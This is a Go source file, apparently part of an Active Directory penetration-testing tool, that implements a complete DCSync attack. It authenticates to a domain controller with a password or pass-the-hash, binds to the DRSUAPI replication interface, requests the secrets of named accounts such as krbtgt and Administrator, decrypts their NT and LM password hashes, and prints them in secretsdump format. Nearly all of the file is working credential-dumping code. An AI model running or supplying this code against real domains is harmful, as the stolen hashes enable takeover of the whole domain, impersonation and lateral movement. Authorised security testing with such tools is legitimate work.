// Package dcsync implements the DCSync attack (MS-DRSR directory replication):
// it asks a DC to replicate a target account's secrets via DRSUAPI
// GetNCChanges and decrypts the returned password hashes / Kerberos keys.
//
// DRSUAPI is only exposed over ncacn_ip_tcp (dynamic port via the endpoint
// mapper on 135), authenticated and sealed — so this uses the go-msrpc DCERPC
// stack rather than the SMB-named-pipe plumbing the rest of pkg/smb uses. The
// session-key-based attribute decryption is handled by go-msrpc's DecryptHash /
// DecryptData (they read the negotiated NTLM session key from the connection).
package dcsync

import (
	"context"
	"encoding/asn1"
	"encoding/hex"
	"fmt"
	"net"
	"strings"

	"github.com/oiweiwei/go-msrpc/dcerpc"
	"github.com/oiweiwei/go-msrpc/midl/uuid"
	"github.com/oiweiwei/go-msrpc/msrpc/ad"
	"github.com/oiweiwei/go-msrpc/msrpc/drsr/drsuapi/v4"
	"github.com/oiweiwei/go-msrpc/msrpc/dtyp"
	"github.com/oiweiwei/go-msrpc/msrpc/epm/epm/v3"
	"github.com/oiweiwei/go-msrpc/ndr"
	"github.com/oiweiwei/go-msrpc/ssp"
	"github.com/oiweiwei/go-msrpc/ssp/credential"
	"github.com/oiweiwei/go-msrpc/ssp/gssapi"

	_ "github.com/oiweiwei/go-msrpc/msrpc/erref/win32"

	"github.com/stingrai-io/stingad/internal/auth"
	"github.com/stingrai-io/stingad/internal/output"
)

// emptyNT/emptyLM are the well-known hashes of an empty password, used when an
// account has no stored hash of that type (so the secretsdump line is complete).
const (
	emptyLM = "aad3b435b51404eeaad3b435b51404ee"
	emptyNT = "31d6cfe0d16ae931b73c59d7e0c089c0"
)

// Secret is one replicated account's recovered credentials.
type Secret struct {
	Account string
	RID     uint32
	LMHash  string
	NTHash  string
	// Extra Kerberos keys / cleartext from supplementalCredentials, if present.
	Extra []string
}

// SecretsdumpLine renders the impacket secretsdump format:
// <domain\account>:<rid>:<lm>:<nt>:::
func (s Secret) SecretsdumpLine() string {
	return fmt.Sprintf("%s:%d:%s:%s:::", s.Account, s.RID, s.LMHash, s.NTHash)
}

// DCSync replicates and decrypts the secrets for each target account
// (sAMAccountName, e.g. "krbtgt", "Administrator", "DC01$").
func DCSync(targets []string) ([]Secret, error) {
	ctx := auth.GetContext()
	if ctx == nil {
		return nil, fmt.Errorf("authentication context not initialized")
	}
	if len(targets) == 0 {
		return nil, fmt.Errorf("no target accounts specified")
	}
	server := ctx.DomainController
	if server == "" {
		return nil, fmt.Errorf("domain controller not set")
	}

	// Register the operator's credentials (password or NT hash for PtH) and the
	// NTLM mechanism with go-msrpc's gssapi.
	acct := ctx.Username
	if ctx.Domain != "" && !strings.Contains(acct, "\\") && !strings.Contains(acct, "@") {
		acct = ctx.Domain + "\\" + acct
	}
	if ctx.Hash != "" {
		gssapi.AddCredential(credential.NewFromNTHash(acct, ctx.Hash))
		output.PrintVerbose("DCSync auth: pass-the-hash as %s", acct)
	} else {
		gssapi.AddCredential(credential.NewFromPassword(acct, ctx.Password))
	}
	gssapi.AddMechanism(ssp.NTLM)

	gctx := gssapi.NewSecurityContext(context.Background())

	output.PrintInfo("Connecting to DRSUAPI on %s (ncacn_ip_tcp via EPM:135)...", server)
	cc, err := dcerpc.Dial(gctx, "ncacn_ip_tcp:"+server,
		epm.EndpointMapper(gctx, net.JoinHostPort(server, "135"), dcerpc.WithInsecure()))
	if err != nil {
		return nil, fmt.Errorf("DRSUAPI dial failed (need TCP 135 + dynamic RPC reachable): %w", err)
	}
	defer cc.Close(gctx)

	cli, err := drsuapi.NewDrsuapiClient(gctx, cc, dcerpc.WithSeal())
	if err != nil {
		return nil, fmt.Errorf("DRSUAPI client (sealed bind) failed: %w", err)
	}

	// DRSBind with the capabilities needed to receive secrets (strong encryption
	// + GetNCChanges v8 request / v6 reply).
	clientCaps := drsuapi.ExtensionsInt{
		Flags:   drsuapi.ExtGetNCChangesRequestV8 | drsuapi.ExtStrongEncryption | drsuapi.ExtGetNCChangesReplyV6,
		ExtCaps: 0xFFFFFFFF,
	}
	capsBytes, err := ndr.Marshal(&clientCaps, ndr.Opaque)
	if err != nil {
		return nil, fmt.Errorf("marshal client capabilities: %w", err)
	}
	bind, err := cli.Bind(gctx, &drsuapi.BindRequest{Client: &drsuapi.Extensions{Data: capsBytes}})
	if err != nil {
		return nil, fmt.Errorf("DRSBind failed (does the account have replication rights?): %w", err)
	}
	output.PrintSuccess("DRS session established")

	var secrets []Secret
	for _, target := range targets {
		// Resolve sAMAccountName -> objectGUID over LDAP. This is more robust than
		// DRSCrackNames, whose SANS-domain name format silently fails to resolve
		// some principals (e.g. krbtgt).
		guid, err := lookupGUID(ctx, target)
		if err != nil {
			output.PrintError("Could not resolve %q: %v", target, err)
			continue
		}
		sec, err := replicateOne(gctx, cli, bind.DRS, target, guid)
		if err != nil {
			output.PrintError("Replicate %q failed: %v", target, err)
			continue
		}
		secrets = append(secrets, sec)
	}
	return secrets, nil
}

// lookupGUID finds an account's objectGUID (as a UUID string) via LDAP.
func lookupGUID(ctx *auth.Context, sam string) (string, error) {
	res, err := ctx.Search(fmt.Sprintf("(sAMAccountName=%s)", sam), []string{"objectGUID"}, "")
	if err != nil {
		return "", err
	}
	if len(res.Entries) == 0 {
		return "", fmt.Errorf("account not found")
	}
	b := res.Entries[0].GetRawAttributeValue("objectGUID")
	if len(b) != 16 {
		return "", fmt.Errorf("objectGUID has %d bytes, want 16", len(b))
	}
	// objectGUID is a GUID in native form: Data1/2/3 little-endian, Data4 as-is.
	return fmt.Sprintf("%02x%02x%02x%02x-%02x%02x-%02x%02x-%02x%02x-%02x%02x%02x%02x%02x%02x",
		b[3], b[2], b[1], b[0], b[5], b[4], b[7], b[6], b[8], b[9], b[10], b[11], b[12], b[13], b[14], b[15]), nil
}

// replicateOne performs GetNCChanges for a single object GUID and decrypts its
// secret attributes.
func replicateOne(gctx context.Context, cli drsuapi.DrsuapiClient, drs *drsuapi.Handle, account, guid string) (Secret, error) {
	nc, err := cli.GetNCChanges(gctx, &drsuapi.GetNCChangesRequest{
		Handle:    drs,
		InVersion: 8,
		In: &drsuapi.MessageGetNCChangesRequest{
			Value: &drsuapi.MessageGetNCChangesRequest_V8{
				V8: &drsuapi.MessageGetNCChangesRequestV8{
					MaxObjectsCount:   1,
					NC:                &drsuapi.DSName{GUID: dtyp.GUIDFromUUID(uuid.MustParse(guid))},
					Flags:             drsuapi.InitSync | drsuapi.GetAncestor | drsuapi.GetAllGroupMembership | drsuapi.WritableReplica,
					ExtendedOperation: drsuapi.ExtendedOperationReplicationObject,
				},
			},
		},
	})
	if err != nil {
		return Secret{}, err
	}

	reply := nc.Out.GetValue().(*drsuapi.MessageGetNCChangesReplyV6)
	prefixes := reply.PrefixTableSource.Build()

	object := map[string]interface{}{}
	for _, attr := range reply.Objects.EntityInfo.AttributeBlock.Attribute {
		oid, err := prefixes.AttributeToOID(attr.AttributeType)
		if err != nil {
			continue // unknown attribute, skip
		}
		var name string
		var vals []interface{}
		for i := range attr.AttributeValue.Values {
			n, val, err := ad.ParseNameAndValue(oid, attr.AttributeValue.Values[i].Value, prefixes)
			if err != nil {
				continue
			}
			if o, ok := val.(asn1.ObjectIdentifier); ok {
				val = o.String()
			}
			name, vals = n, append(vals, val)
		}
		if name != "" {
			if len(vals) > 1 {
				object[name] = vals
			} else if len(vals) == 1 {
				object[name] = vals[0]
			}
		}
	}

	sid, _ := object["objectSid"].(*dtyp.SID)
	rid := uint32(0)
	if sid != nil && len(sid.SubAuthority) > 0 {
		rid = sid.SubAuthority[len(sid.SubAuthority)-1]
	}

	sec := Secret{Account: account, RID: rid, LMHash: emptyLM, NTHash: emptyNT}

	if b, _ := object["unicodePwd"].([]byte); len(b) != 0 {
		if pwd, err := drsuapi.DecryptHash(cli.Conn().Context(), rid, b); err == nil && len(pwd) != 0 {
			sec.NTHash = hex.EncodeToString(pwd)
		}
	}
	if b, _ := object["dBCSPwd"].([]byte); len(b) != 0 {
		if pwd, err := drsuapi.DecryptHash(cli.Conn().Context(), rid, b); err == nil && len(pwd) != 0 {
			sec.LMHash = hex.EncodeToString(pwd)
		}
	}

	return sec, nil
}
